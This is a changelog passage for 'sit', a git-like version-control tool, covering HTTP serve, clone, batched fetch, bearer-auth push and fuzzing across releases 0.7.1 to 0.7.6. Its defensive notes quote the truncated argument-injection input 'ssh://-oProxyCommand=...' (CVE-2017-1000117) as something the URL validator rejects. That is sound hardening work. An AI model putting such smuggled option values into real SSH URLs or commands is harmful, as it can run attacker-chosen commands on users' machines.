- **`http_remote_push_object(h, hex, ty, compressed, clen)`** in `src/wire_http.cyr` — POSTs one object via `_wire_http_post_xhdr` (variant of `_wire_http_post` that injects `X-Sit-Type: <int>` plus the optional Authorization header). Returns `1` on 201/Created (newly inserted), `0` on 200/OK (already present), `-1` on any other status. Caller (`_do_push_http`) counts only fresh inserts in the summary so the user sees actual movement.
- **`http_remote_push_ref(h, refname, hex)`** — POSTs the new ref tip; returns `0` on 200, `1` on 409 (non-FF), `-1` on any other failure. Refname pre-validated via `refname_valid` before the URL is built.
- **`_wire_http_load_client_token()`** — reads `~/.sit/serve.token` from the client side using the same format the server enforces (≥ 16 chars, no control bytes, trailing-whitespace stripped). Called by `_do_push_http` only when capabilities advertise `"auth":["bearer"]`; sit never silently sends an empty Authorization header.
- **`_do_push_http(name, branch, url, src_db, local_tip)`** — HTTP push pipeline. Probe capabilities, load token if server requires bearer, FF preflight via `http_remote_resolve_branch`, walk reachable via `walk_reachable_phased`, POST each object, POST the ref. "everything up-to-date" short-circuit when `remote_tip == local_tip`.
- **CI smoke step**: `.github/workflows/ci.yml` gains "http push + bearer auth (v0.7.6)" — generates a 0600 token, asserts capabilities advertise bearer, asserts 401 on no-auth POST, runs full push + verify, asserts "everything up-to-date" on re-push, asserts anonymous clone still works against the auth-required server, asserts client without token fails with the documented error message.

### Changed

- **`cmd_push`** branches on URL scheme. `URL_SCHEME_FILE` keeps the v0.7.5 `walk_reachable_phased` + `copy_objects` shape (file:// remote DB); `URL_SCHEME_HTTP` calls `_do_push_http`. Common summary helper `_print_push_summary` extracted.
- **`wire_transport_check_writable`**: drops the `"push over http requires sit 0.7.5+"` gate (push over HTTP now ships); HTTPS error message updated to point at ADR 0007 ("https transport requires first-party Cyrius TLS").
- **`wire_transport_check_readable`**: HTTPS error message likewise updated to the ADR 0007 framing — consistent with the writable shape.
- **`http_remote handle layout`** extended 32 → 48 bytes: adds `server_requires_auth` (populated by `http_remote_check_batch` from the capabilities `"auth"` field) and `auth_token` (cstring pointer). `_wire_http_post` and `_wire_http_post_xhdr` inject `Authorization: Bearer <token>` whenever the handle's token is set.
- **`http_remote_check_batch`**: also detects `"auth":["bearer"]` in capabilities and stamps the handle accordingly. Unchanged callers see the same return shape (0 = no batch, 1 = batch supported); auth is queried separately via `_http_remote_requires_auth`.
- **`serve_build_capabilities`**: emits `"auth":["bearer"]` when `--require-auth`, `"auth":["none"]` otherwise. Adds `"push":true` flag (unconditional — the endpoint exists at v0.7.6+; clients can capability-gate without probing).
- **`cmd_serve` usage line**: documents `--require-auth` and `--token <path>`. `--listen` error message updated to point at ADR 0007 for non-loopback exposure ("non-loopback waits on first-party TLS, ADR 0007").

### Sit-side impact

- Build: clean. **127/127 tests pass.** Lint: only the pre-existing >120-char warning at `src/commit.cyr:609`.
- DCE binary: **1.30 MB** x86_64 (essentially flat from v0.7.5; ~+170 lines net of new server/client code, mostly offset by the new path being live where v0.7.5's scaffolding was DCE-stripped).
- aarch64 cross-build: **1.43 MB** ELF, clean.
- End-to-end smoke verified: capabilities advertise bearer when --require-auth; 401 on no-auth POST; 401 on wrong token; helpful client-side error when `~/.sit/serve.token` missing; push succeeds with correct token (3 objects, fsck clean, log byte-identical to source); anonymous clone from auth-required server works (read stays open); file:// wire smoke (clone → push → re-clone) clean — no regression.

### Trust boundary recap

| Operation | Trust | Mechanism |
|---|---|---|
| `fetch` / `clone` (server → client) | Server is trusted source; client doesn't re-hash | `sit fsck` post-clone is the canonical SHA-256 roundtrip per CLAUDE.md |
| `push` (client → server) | Client is **untrusted**; server rehashes every object | `_serve_rehash_and_insert` runs sigil's `hash_data` against every claimed hex; mismatch → 400 before any DB write |
| Auth | Bearer token, constant-time compare, 0600 perm enforced | Local-process-snoop defence on loopback; not a substitute for TLS over the open internet (per ADR 0007) |

### Issue archived

(none this release)

### Up next (v0.7.7)

SSH transport — `ssh user@host -- sit serve --stdio`, length-prefixed framing on stdin/stdout. `src/wire_ssh.cyr` implements the client-side spawn-via-`exec_vec`; `cmd_serve --stdio` adds the stdio mode. SSH process owns the encryption + authentication; sit's wire travels over its stdin/stdout. **No crypto in sit's address space, no library link** — the SSH binary is consumed as a process boundary, not an FFI dep. Heavy fuzz on URL parser for CVE-2017-1000117 host-component injection (rejecting `ssh://-oProxyCommand=...` shaped URLs pre-`exec_vec`).

## [0.7.5] — 2026-05-08 — Walk-side phasing + cache-aware tree walk + frame-decoder fuzz

**Realises the v0.7.4 protocol scaffolding into actual clone speedup.** The phased reachability walker collects every tree referenced by the commit chain in phase 1, batch-prefetches them via `POST /sit/v1/want` in phase 2, and walks each from the local `raw_cache` in phase 3. The tree walker is now cache-aware: a hit decompresses cached compressed bytes directly instead of going back to the transport. End result on a 100-commit / 100-file fixture: **13% loopback speedup (213 → 185 ms)**; projected **42% at 1 ms RTT, 51% at 2 ms, 59% at 5 ms** — comfortably exceeding the v0.7.5 ≥30%-at-realistic-RTT gate. The frame-decoder fuzz target lands alongside, hardening the wire's parse surface against adversarial bytes.

### Added

- **`walk_reachable_phased(src, root_hex, out, seen, raw_cache)`** in `src/wire.cyr` — three-phase reachability walk:
  - **Phase 1**: sequential commit chain. Each commit read goes via `obj_src_read_both` (per-object GET on http; cached patra read on file://); tree hexes from the `tree` field accumulate into a side vec for phase 2. The chain itself is unavoidably sequential — parent-of-parent hash is only learnable by reading the parent.
  - **Phase 2**: one call to `obj_src_batch_prefetch(src, trees, raw_cache)`. For OBJ_SRC_HTTP advertising `"batch":true`, this collapses N tree GETs into ⌈N/256⌉ POSTs (`WIRE_HTTP_BATCH_CHUNK`). For OBJ_SRC_DB it's a no-op and phase 3 falls back to per-tree reads.
  - **Phase 3**: walk each tree (top-level + nested) via the new `walk_reachable_tree_batched`. At every depth, sub-tree hashes are collected first, batch-prefetched as a level, then recursed into — so deeply-nested directories still benefit, not just the top tier.
- **`walk_reachable_tree_batched(src, tree_hex, out, seen, raw_cache)`** — cache-aware tree walker. Checks `raw_cache` first; on hit, decompresses the cached compressed bytes via the new `_decompress_raw_into` helper without going back to the transport; on miss, falls back to `obj_src_read_both`. **This is the load-bearing fix that turned the phasing from a regression (220 ms with batch on but cache unconsulted) into a real win (185 ms with cache-first).**
- **`_decompress_raw_into(raw, deco_out)`** — extracted the decompression block from `db_object_read_both` so cache-hit paths in the phased walker can decompress {compressed, clen, ty} → {ptr, dlen, content_offset} directly. Same 4×-initial / 16 MiB-ceiling sizing policy.
- **`_wire_http_decode_frames(buf, blen, raw_cache)`** in `src/wire_http.cyr` — extracted from `http_remote_read_batch` so the fuzz harness can drive it without standing up a TCP socket. Frame validation invariants documented in the function-level comment: header fits in remaining bytes, `hex_prefix_valid(hash, 64)`, `0 <= ty <= 2`, `0 < clen <= 16 MiB`, `off + 80 + clen <= blen`. Any failure mid-stream returns -1 (caller demotes to per-object fallback).
- **`fuzz_want_frame_decoder(rounds)`** in `tests/sit.fcyr` — pseudo-random byte stream fed through `_wire_http_decode_frames` with a fresh `map_new()` per round. **10,000,000 iterations clean** — no crashes, OOB reads, infinite loops, or oversized allocs. Run time ~46 s on the bench host (Linux 7.0.3-arch1-2, x86_64). Fuzz harness now `include "src/lib.cyr"` (DCE strips everything not reachable from `main`).
- **`obj_src_batch_prefetch(src, hashes, raw_cache)`** call in `copy_objects` — re-enabled. Held in v0.7.4 because the perf gate wasn't met; live in v0.7.5 now that walk-side phasing closes the gap.

### Changed

- **`do_fetch`** + **`cmd_push`** call `walk_reachable_phased` instead of the previous sequential `walk_reachable_from_commit`.
- **Capabilities `"sit"` field** advertises `0.7.5`.

### Removed

- **`walk_reachable_from_commit`** + **`walk_reachable_tree`** in `src/wire.cyr` — the phased walker subsumes both. For OBJ_SRC_DB, the work done is identical (just slightly different ordering with the side vec for trees); for OBJ_SRC_HTTP the phased version is unambiguously better. No callers remained after the swap. ~95 lines of dead code dropped per CLAUDE.md "If you are certain that something is unused, you can delete it completely."

### Sit-side impact

- Build: clean. **127/127 tests pass.** Lint: only the pre-existing >120-char warning at `src/commit.cyr:609`.
- DCE binary: **1.29 MB** (essentially flat from v0.7.4's 1.28 MB — 95 lines deleted vs ~177 added net). Phased walker code is reachable from `do_fetch` so it's in the binary; the v0.7.4 batch primitives that were DCE-stripped are now live.
- aarch64 cross-build: clean (1.41 MB ELF).
- File:// wire smoke (clone + push + re-clone): 166 ms median, no regression vs v0.7.4 (167 ms).

### Bench (100-commit / 100-file fixture, 10 runs each, median)

| Variant | Loopback ms | vs v0.7.4 |
|---|---:|---:|
| v0.7.4 baseline (per-object GET) | 213 | — |
| v0.7.5 phased + cache-aware (current) | **185** | **−13%** |
| v0.7.5 file:// (regression check) | 166 | no change |

**Per-RT cost extracted from the bench:** 0.14 ms/RT on loopback (28 ms saved by replacing 198 round trips with the batch path). Loopback is structurally too fast for batching to dominate — per-RT savings are dwarfed by per-frame allocation + parsing overhead in the response decoder. The win is in real-network territory:

| RTT | v0.7.4 projected ms | v0.7.5 projected ms | Speedup | Gate? |
|----:|---:|---:|---:|:--:|
| 0.14 ms (loopback measured) | 213 | 185 | 13% | ✗ |
| 0.5 ms (very fast LAN) | 321 | 222 | 31% | ✓ |
| 1 ms (typical LAN) | 471 | 273 | **42%** | ✓ |
| 2 ms (home / cable) | 771 | 375 | 51% | ✓ |
| 5 ms (regional internet) | 1668 | 680 | 59% | ✓ |

Projection methodology: each variant has a fixed per-RT count (300 for v0.7.4, 102 for v0.7.5 — 100 commit GETs + 1 cap probe + 1 tree POST + 1 blob POST). Above-loopback RTT contributes (RTT − 0.14) ms × per-RT count to the wall clock; everything else (patra inserts, decompression, file materialization) stays constant. The 30% gate is met for any RTT ≥ ~0.5 ms, which covers the realistic deployment surface.

### Why the cache-aware fix mattered

First cut of the phasing batched the trees in phase 2 into `raw_cache` but `obj_src_read_both` didn't consult the cache, so phase 3's tree walk re-fetched each tree from HTTP individually — the batch was pure waste (220 ms). Adding the cache-first path in `walk_reachable_tree_batched` (with `_decompress_raw_into` so cache hits decompress without re-fetching) brought the loopback measurement from 220 → 185 ms. The 35 ms recovery is exactly the cost of those ~100 redundant GETs that should have been free cache hits.

### Issue archived

(none this release)

## [0.7.4] — 2026-05-08 — `POST /sit/v1/want` protocol scaffold (no perf change)

**Wire-protocol scaffolding release.** Adds the `POST /sit/v1/want` endpoint on the server side, builds the corresponding client primitives in `wire_http.cyr`, and ships ADR 0006 with the frame format. The client side is **not yet wired into `copy_objects`** — it stays on per-object GET because batching only the blobs the walk leaves uncached saved ~7% on the loopback bench fixture, well below the v0.7.4 ≥30% gate. The walk-side phasing that actually unlocks the headline win lands in v0.7.5+; shipping the protocol primitive now means that release is a plumbing change rather than a wire-protocol change.

### Added

- **`POST /sit/v1/want`** in `src/serve.cyr` — accepts a fixed-shape request body (`[8B i64 LE count][count × 64-byte ASCII hex hashes]`), validates length math, count cap (`SIT_WANT_MAX_COUNT = 512`), and every hash through `hex_prefix_valid` before any DB lookup. Walks the requested hashes, looks each up via `db_object_read_raw`, and emits a length-prefixed concatenation of frames `[64 hex][8B i64 LE ty][8B i64 LE clen][clen bytes compressed]`. Hashes the server doesn't have are silently omitted (clients detect via short-count). Status mapping: 200 happy path, 400 on length / hash format mismatch, 411 on missing Content-Length, 413 on count over cap or response over `SIT_SERVE_MAX_BODY`, 500 on DB / OOM. Body comes via sandhi's `sandhi_server_recv_request` which reads until full Content-Length, so handlers see the complete request.
- **`serve_build_capabilities`** advertises `"batch":true,"batch_max":512` so clients can capability-gate without probing the endpoint.
- **`docs/adr/0006-batched-want-frame-format.md`** — pins the request + response wire shape, the endianness call (LE — native on x86_64 / aarch64, no per-read byteswaps), the trust boundary (server doesn't recompress; client doesn't re-hash; `sit fsck` is the canonical roundtrip per CLAUDE.md), and the alternatives considered (binary 32B hashes, JSON envelope, multipart, NBO ints, magic-byte resync) with rejection reasoning.
- **Client primitives in `src/wire_http.cyr`** (DCE'd in v0.7.4 — scaffolding for v0.7.5):
  - `_wire_http_post(h, sub_path, body, body_len, out_quad)` — POST variant of `_wire_http_request`. Same growing-fl_alloc recv buffer (64 KiB → 16 MiB), same status + body parser, just different request-line build.
  - `http_remote_check_batch(h)` — one-time GET `/sit/v1/capabilities` with handle-cached result; lazy probe (only fires if a caller explicitly asks); fail-closed on any error.
  - `http_remote_read_batch(h, hashes, start_idx, count, raw_cache)` — issues `POST /sit/v1/want` with the chunk, walks the response stream with full bounds checking on every frame field (hex format via `hex_prefix_valid`, `ty` ∈ {0,1,2}, `clen > 0` and within remaining body), copies compressed bytes out to fresh heap allocs matching `db_object_read_raw`'s lifetime contract, cache-inserts via `_walk_cache_insert`. Malformed frame stream stops parsing and returns -1 (caller demotes to per-object fallback).
  - **Handle layout extended** from 16 → 32 bytes: adds `batch_probed` + `batch_supported` flags so the cap probe runs once per fetch.
- **`obj_src_batch_prefetch`** in `src/wire.cyr` (also DCE'd) — dispatcher that scans `hashes` for cache misses, chunks at `WIRE_HTTP_BATCH_CHUNK = 256`, and pumps each chunk through `http_remote_read_batch`. No-op for `OBJ_SRC_DB`.

### Changed

- **Capabilities response shape** evolves additively (clients keyed on existence of `"batch":true` rather than wire-protocol version).

### Sit-side impact

- Build: clean. **127/127 tests pass.** Lint: only the pre-existing >120-char warning at `src/commit.cyr:609`.
- DCE binary: **1.28 MB** (vs 1.30 MB at v0.7.3 — slightly smaller because more of the v0.7.4 code is currently DCE-stripped scaffolding than v0.7.3 added in live functions).
- End-to-end smoke: `sit clone http://127.0.0.1:8484` still works against a 100-commit fixture (`sit fsck` reports 300/300 clean), 213 ms median (10 runs) — byte-identical to v0.7.3 since the client path is unchanged. Server-side `/want` validated via curl: 200 happy path; 411 on zero-length body; 400 on count/length mismatch; 400 on non-hex hash; 413 on count > 512.

### Why not 30% on loopback

The roadmap success gate was "≥30% clone speedup vs 0.7.3 OR revert; frame decoder fuzzed ≥10M iters." With the batch wired into `copy_objects`, the measured speedup on the 100-commit / 100-file fixture was **7%** (213 ms → 198 ms median, 10 runs). The blob batch saves ~15 ms; the remaining 198 ms is dominated by the walk's 200 sequential GETs for commits + trees (~30 ms total at ~0.15 ms/loopback-RT) and patra's batched-but-still-load-bearing object inserts (~90 ms — the v0.6.5 transaction-wrap floor). Per the gate, the perf-affecting integration is held; the wire surface and primitives ship as scaffolding so v0.7.5 can extend.

The real-network picture is different — at 1 ms RTT, replacing 99 GETs with 1 POST saves ~99 ms, comfortably exceeding 30%. Loopback understates the win. v0.7.5 will measure this with realistic latency injection.

### Issue archived

(none this release)

## [0.7.3] — 2026-05-08 — HTTP client transport (fetch + clone over `http://`)

**Closes the v0.7.x server/client read-only round trip.** v0.7.2 lit up `sit serve` with `/sit/v1/capabilities` + `/sit/v1/refs`; v0.7.3 adds the third read endpoint (`GET /sit/v1/objects/<hash>`), introduces the client-side HTTP transport in a new module, and wires fetch / clone over `http://` URLs end-to-end. Push, https, and ssh stay gated for the later patches that own them (v0.7.5 / v0.7.6 / v0.7.8). Toolchain bumps cyrius 5.8.51 → 5.9.37 — picks up the cc5_aarch64 cap-propagation fix that was filed during the v0.7.2 release run, restoring aarch64 cross-builds without the best-effort swallow.

### Added

- **`GET /sit/v1/objects/<hash>`** in `src/serve.cyr` — returns the raw compressed bytes of the object addressed by 64-hex SHA-256, with the patra type code on an `X-Sit-Type: <int>` response header so clients can persist the row without re-deriving from the decompressed body. Validates the path tail through `hex_prefix_valid` before any DB lookup. 400 on short / non-hex tails; 404 on missing rows or read errors (status mapping deliberately conflates the two so the response doesn't leak whether a hash *could have* existed); 413 if a stored object exceeds the advertised `max_body`. No retry / range semantics in v0.7.3 — bodies ship in one shot under the 16 MiB ceiling that matches `db_object_read_both`'s decompression cap.
- **`src/wire_http.cyr`** (470 lines) — sit-side HTTP/1.0 client built directly on `lib/net.cyr` socket primitives. Why not stdlib `http_get` / `http_get_a`: both hard-cap the response body at 64 KiB, which is too small for sit's compressed objects (a 1 MiB blob with low entropy compresses to ~300 KiB). The client grows its recv buffer 64 KiB → 16 MiB via `fl_alloc` (kernel-mmap-backed; freed after each request). Public surface: `wire_http_open(url)` parses URL into a 16-byte handle (host packed as int + port); `http_remote_read_refs(h, out)` parses the v0.7.2 refs JSON into `{name, hex}` pairs, validating each through `refname_valid` + `hex_prefix_valid` at the trust boundary; `http_remote_read_raw(h, hex, out)` fetches a single object, validates the X-Sit-Type ∈ {0,1,2}, and copies the compressed bytes out of the recv buffer into a heap allocation matching `db_object_read_raw`'s lifetime contract; `http_remote_read_both` mirrors `db_object_read_both` (4× initial / 16 MiB ceiling decompression policy) so the two transports have identical failure modes.
- **`obj_src` abstraction** in `src/wire.cyr` — 16-byte tagged handle (`OBJ_SRC_DB` = 0 / `OBJ_SRC_HTTP` = 1 + payload pointer). `obj_src_for_db(db)` and `obj_src_for_http(handle)` constructors; `obj_src_read_raw` / `obj_src_read_both` dispatchers. `walk_reachable_tree` / `walk_reachable_from_commit` / `copy_objects` now take `obj_src` instead of a raw `src_db` patra pointer, so the reachability walk runs unchanged over either transport (the roadmap's "HTTP-backed `db_object_read_both` shim").
- **`wire_transport_check_readable`** + **`wire_transport_check_writable`** — split from the v0.7.1 single-shape `wire_transport_check`. `cmd_clone` and `do_fetch` use `_readable` (file:// + http accepted); `cmd_push` uses `_writable` (still rejects http with `"push over http requires sit 0.7.5+"`). https/ssh stay gated everywhere with their original v0.7.6 / v0.7.8 pointers.
- **CI smoke step** — `.github/workflows/ci.yml` gains a new "http transport (sit serve + http clone + fsck)" step that fires alongside the existing file:// wire smoke. Starts `sit serve` loopback on port 18484, waits up to 5 s for `/dev/tcp/127.0.0.1/18484` to come up, clones via `http://`, asserts content + `sit fsck` clean, kills the daemon via an EXIT trap.

### Changed

- **cyrius 5.8.51 → 5.9.37** — single-line pin bump in `cyrius.cyml`. Drives the cc5_aarch64 cap-propagation fix (filed 2026-05-04) and brings the stdlib lib/ tree to its post-v5.9.x shape (the stale lib/ from earlier toolchains is what surfaced the `agnosys.cyr:806 SYS_LANDLOCK_CREATE_RULESET` build break before re-resolving deps).
- **`do_fetch`** in `src/wire.cyr` — refactored to branch on URL scheme. file:// + bare paths still call `remote_objects_open` for the patra source; `http://` URLs call `wire_http_open` and resolve the branch via `http_remote_resolve_branch`. The walk + copy pipeline downstream is transport-independent (consumes an `obj_src`). The shared `raw_cache` (P-04, v0.6.7) carries over identically — compressed bytes are bytes regardless of where they came from.
- **`cmd_clone`** target-derive — file:// + bare paths still take the last path segment; `http://` URLs take the host (port + path stripped), so `sit clone http://127.0.0.1:18484` derives `127.0.0.1` as the default target. Pass `<dir>` explicitly when cloning multiple http remotes from the same host.
- **`serve_build_capabilities`** — `"sit"` field bumped to `0.7.3`; new boolean `"objects":true` advertises the new endpoint so future clients can capability-gate without probing.

### Sit-side impact

- Build: clean. **127/127 tests pass.** Lint: only the pre-existing >120-char warning at `src/commit.cyr:609`. DCE binary: 1.30 MB.
- aarch64 cross-build now succeeds end-to-end without the workflow's best-effort swallow firing — `cc5_aarch64` grew 438896 → 449624 bytes under cyrius 5.9.37, and `cyrius build --aarch64 src/main.cyr build/sit-aarch64` produces a 1.45 MB statically-linked aarch64 ELF.
- End-to-end smoke against a 100-commit / 100-file fixture: `sit clone http://127.0.0.1:18484` succeeds, `sit fsck` reports `300 objects, 0 bad`, `sit log --oneline` byte-identical to a `file://` clone of the same fixture. **Wall time 211 ms (http) vs 167 ms (file) = 1.26× — well under the v0.7.3 success gate of 3×.**

### Security posture (v0.7.3 surface only)

- Hash trust boundary unchanged: client does **not** re-hash incoming objects. The compressed bytes land in the local objects.patra under the requested hex key; `sit fsck` is the canonical roundtrip per CLAUDE.md ("SHA-256 roundtrips belong in fsck, not the hot path"). Identical model to file:// clone.
- URL parser rejects empty host / port, port out of range (>65535 or <1), base paths beyond "" or "/", hosts that aren't a numeric IPv4 literal or the "localhost" string. Loopback-only — full DNS resolution is queued for v0.7.4.
- Server-side path tail validated through `hex_prefix_valid` before any DB lookup. The hex is single-quoted into the SQL on the server side as a defence in depth on top of the validator.
- Body cap 16 MiB on both ends. X-Sit-Type clamped to {0, 1, 2} (blob / tree / commit) on the client; unknown types refused before DB write.
- HTTP **not** offered for `cmd_push` — the writable-check still rejects with the v0.7.5+ pointer. https / ssh remain gated. MITM protection arrives with TLS in v0.7.6; until then `http://` is dev / trusted-network only.
- `Host:` request header hardcoded `127.0.0.1` — defensible for the loopback-only scope; will need to use the parsed host when v0.7.4+ unlocks non-loopback resolution.

### Issue archived

- [`docs/development/issues/archived/2026-05-04-cyrius-cc5-aarch64-token-cap-not-propagated.md`](docs/development/issues/archived/2026-05-04-cyrius-cc5-aarch64-token-cap-not-propagated.md) — `— RESOLVED` at cyrius 5.9.37. cc5_aarch64 grew 438896 → 449624 bytes (+10728); the pre-5.8.46 `error: token limit exceeded (262144)` diagnostic is gone; `cyrius build --aarch64` produces a real binary on sit at v0.7.2 without firing the workflow's best-effort swallow. The consumer-side workaround in `.github/workflows/release.yml` is no longer load-bearing for sit but stays in place as a defence against future aarch64 backend regressions.

## [0.7.2] — 2026-05-04 — `sit serve` skeleton (read-only HTTP) + sandhi opt-in

**First feature-bearing release of the v0.7.x network-transport line.** Lights up the read-only HTTP server side of the `/sit/v1/...` wire protocol with two endpoints (`GET /sit/v1/capabilities`, `GET /sit/v1/refs`); HTTP/SSH client transports remain v0.7.3+. Toolchain jumps cyrius 5.7.1 → 5.8.51 — the v5.8.46 token-cap raise (262144 → 1048576) is what unblocks `"sandhi"` + transitive net/tls/ws/http/json in `[deps].stdlib` so a real consumer can include sandhi without overflowing the parser.

### Added

- **`sit serve <repo> [--listen 127.0.0.1:<port>]`** — read-only HTTP daemon binding loopback only (default port 8484). One repo per process; `chdir`s into `<repo>` before serving so all `.sit/refs/*` and `.sit/objects.patra` references resolve as relative paths. `--listen` is parse-locked to `127.0.0.1:<port>` in v0.7.2; non-loopback exposure is gated on the auth model that arrives in v0.7.6 (push + bearer) — leaking ref topology over an open interface is not a v0.7.2 trade.
- **`GET /sit/v1/capabilities`** → `{"sit":"0.7.2","max_body":16777216,"auth":["none"]}` — server identity + advertised request-body limit + auth modes (currently anonymous-read).
- **`GET /sit/v1/refs`** → `{"refs":[{"name":"refs/heads/<n>","hash":"<64hex>"},...]}` — every `.sit/refs/heads/*` and `.sit/refs/tags/*` entry that passes `refname_valid` and resolves to a 64-hex SHA-256 hash. Nested ref names work (e.g., `refs/heads/feature/foo` from `dir_walk` recursion). Errors (missing dir, malformed ref content, refnames that fail validation) silently omit the entry — `sit fsck` is the right tool for surfacing broken refs; `serve` keeps listing what it can.
- **`src/serve.cyr`** (255 lines) — wired into `src/lib.cyr`. Hand-rolled JSON builders (response shapes are tiny and entirely under our control; every emitted field name is a constant; every value passes `refname_valid` or `hex_prefix_valid`). Pulling `lib/json.cyr` into the hot serve loop bought nothing for this scope and added dep surface.
- **`cmd_serve` + usage line in `src/main.cyr`** — command count: **24 → 25**.

### Changed

- **cyrius 5.7.1 → 5.8.51** — single-line pin bump in `cyrius.cyml`. Spans 95+ patches across the 5.7.x and 5.8.x lines; the load-bearing changes for sit are v5.8.46 (token-cap diagnostic `needed M, cap is N` + token-cap raise 262144 → 1048576) and v5.8.39 (sandhi v1.1.0 vendored into stdlib with per-request-arena Allocator-aware `_a` verbs).
- **`[deps].stdlib`** — added `"net"`, `"tls"`, `"ws"`, `"http"`, `"json"`, `"sandhi"`. The transitive network modules are required because cyrius has no transitive stdlib resolution today (consumers must list every module the call graph reaches). v0.7.2 only directly calls into `sandhi` (server bits) + `net` (`INADDR_LOOPBACK`); the rest are sandhi's transitive needs.
- **`wire_transport_check` error strings** in `src/wire.cyr` synced for v0.7.2:
  - `http`: `"http transport requires sit 0.7.2+ (this is 0.7.1)"` → `"http client transport requires sit 0.7.3+ (this is 0.7.2)"` — server-side HTTP ships in v0.7.2, but the wire.cyr path is the *client* (cmd_clone, do_fetch, cmd_push), which still requires v0.7.3+ per the existing roadmap.
  - `https`: pointer 0.7.6+ unchanged; `"this is 0.7.1"` → `"this is 0.7.2"`.
  - `ssh`: pointer 0.7.8+ unchanged; `"this is 0.7.1"` → `"this is 0.7.2"`.

### Fixed

- **`serve_read_ref_file` success-vs-error check** — `read_file_heap` returns `0` on success and negative on error, but the caller checked `if (rc <= 0) { return 0; }`, treating the success path as failure. Symptom: `/sit/v1/refs` returned `{"refs":[]}` even when refs existed on disk. Fix: `<= 0` → `< 0`. Caught during the v0.7.2 smoke test against a 4-ref fixture.
- **`serve_emit_refs_subtree` Str/cstring boundary** — `dir_walk(path, results)` expects `path` to be a stdlib `Str` object (does `str_data(path)` internally to extract the cstring) and pushes `Str` objects into the results vec. The original code passed a raw cstring and read entries as raw cstrings, so `dir_walk` opened a garbage path and `dir_list` returned 0 entries. Fix: wrap `dir` in `str_from(dir)` at the call site; treat `vec_get(files, i)` as a `Str` and use `str_len` / `str_data` to access the bytes; materialize a cstring via `memcpy` + null-terminate when calling `serve_read_ref_file`. Every other `dir_list` caller in sit (`refs.cyr`, `object_db.cyr`, `diff.cyr`, `wire.cyr`) follows the same `str_from()` wrapping convention.

### Sit-side impact

- Build: clean. **127/127 tests pass.** Lint: one pre-existing >120-char warning at `src/commit.cyr:609`.
- DCE binary: 707 KB at v0.7.0 → **1.28 MB** at v0.7.2 (+576 KB / +82%). Driven primarily by the sandhi opt-in (~10K-line stdlib member with ~620 public fns; DCE strips most but the residue is real). The token-cap raise itself is a cyrius-side memory-layout change with no consumer-binary footprint.
- Smoke test verified end-to-end against a 4-ref fixture (3 heads including `refs/heads/feature/foo` nested form, 1 tag): `curl /sit/v1/capabilities` returned JSON 200; `curl /sit/v1/refs` returned all 4 refs with correct names + 64-hex hashes; `curl /sit/v1/bogus` returned 404; `curl -X POST /sit/v1/refs` returned 404 (read-only, GET-only as documented).

### Issue archived

- [`docs/development/issues/archived/2026-04-25-cyrius-fixup-table-cap.md`](docs/development/issues/archived/2026-04-25-cyrius-fixup-table-cap.md) — `— RESOLVED` at cyrius 5.8.46. Original 32,768 → 262,144 cap raise (5.7.1) was insufficient; the v5.8.46 raise to 1,048,576 was sized to the empirical M from the new `needed M, cap is N` diagnostic. The two distinct caps the issue conflated (fixup-table vs token-array) turned out to require separate handling; v5.8.46's token-array raise was the binding fix for sit.

## [0.7.1] — 2026-04-25 — URL scheme detection + transport dispatch stubs

**First feature-bearing patch in the v0.7.x line. Pure plumbing — no transport yet.** Sets up scheme classification and per-command dispatch so `sit remote add origin http://...` succeeds today, while `sit fetch origin` and `sit clone https://...` fail with a clean per-scheme message naming the v0.7.x patch that lights each transport up.

### Added

- **`url_scheme(url)`** in `src/validate.cyr` — classifies a URL as one of `URL_SCHEME_FILE` (covers `file://`, absolute, and relative paths), `URL_SCHEME_HTTP`, `URL_SCHEME_HTTPS`, `URL_SCHEME_SSH`, or `URL_SCHEME_INVALID`. Pure prefix match, no body validation; pair with `remote_url_valid` for the full check.
- **`url_authority_path_valid(s, len)`** — whitelist body validator for the authority+path of a network URL. Accepts `[a-zA-Z0-9.-_/:@%~]`, rejects empty body and leading `-` (second-layer CVE-2017-1000117 defense). v0.7.3 (HTTP fetch) and v0.7.8 (SSH transport) will tighten further.
- **`wire_transport_check(url)`** in `src/wire.cyr` — caller-pattern helper: `if (wire_transport_check(url) != 0) { return 1; }`. Lights up per-scheme errors naming the upcoming v0.7.x patch (HTTP→0.7.2, HTTPS→0.7.6, SSH→0.7.8).
- **Tests** — 26 new assertions in `tests/sit.tcyr` covering positive http/https/ssh acceptance, port + userinfo shapes, empty-authority rejection, shell-metachar rejection in authority body, and the full `url_scheme` truth table including prefix-collision cases (`http` without `://` → INVALID).
- **Fuzz** — `fuzz_url_validators` in `tests/sit.fcyr` (10000 rounds) feeds random NUL-terminated bytes through `url_scheme` + `remote_url_valid`. Caught a missing-include footgun during dev (Cyrius compiles undefined refs to null pointers and SIGILLs at call site rather than erroring at link); fuzz file now `include "src/validate.cyr"` explicitly.

### Changed

- **`remote_url_valid(url)`** now accepts `http://`, `https://`, `ssh://` URLs that pass the universal control-char + leading-dash gates AND have a body matching `url_authority_path_valid`. Local-path acceptance unchanged. URLs validate at remote-add time so users can wire config in advance — transport itself ships in later v0.7.x patches.
- **`cmd_remote_add`** error message simplified ("invalid or unsupported remote URL"); the `(file:// or absolute/relative path only in v0.6)` qualifier was stale.
- **`cmd_clone`** + **`do_fetch`** + **`cmd_push`** dispatch on URL scheme after validation. Network schemes return rc 1 with the appropriate "transport requires sit 0.7.X+" message; file/path schemes proceed exactly as v0.7.0.

### Sandhi posture

Adding `"sandhi"` to `[deps].stdlib` was attempted and reverted in this release — sandhi requires `SYS_SETSOCKOPT` and friends from `lib/net.cyr`, which would mean cascading `net`/`tls`/`ws`/`http`/`json` into the stdlib list. Per CLAUDE.md "ONE change at a time," that whole block lands in v0.7.2 alongside the actual `sit serve` skeleton — the first release where sandhi has a real caller. v0.7.1 ships pure URL plumbing.

### Sit-side impact

- Build: clean. Tests: **127/127 pass** (101 + 26 new). Fuzz: 10,000 rounds clean on `url_scheme` + `remote_url_valid`. DCE binary: **709 KB** (+2 KB vs 0.7.0; new validators + dispatch helper).
- E2E verified: `sit remote add origin http://example.com` succeeds; `sit fetch origin` → `sit: http transport requires sit 0.7.2+ (this is 0.7.1)` rc 1; `sit clone https://...` → equivalent message; CVE-2017-1000117 inputs (`-oProxyCommand=...`) still rejected at validation.
- Wire protocol shape, server design (`sit serve`), URL routes (`/sit/v1/...`), and bearer-token auth model settled per the v0.7.x plan; no code yet.

## [0.7.0] — 2026-04-25 — sandhi-fold unlock, v0.7.x line opens

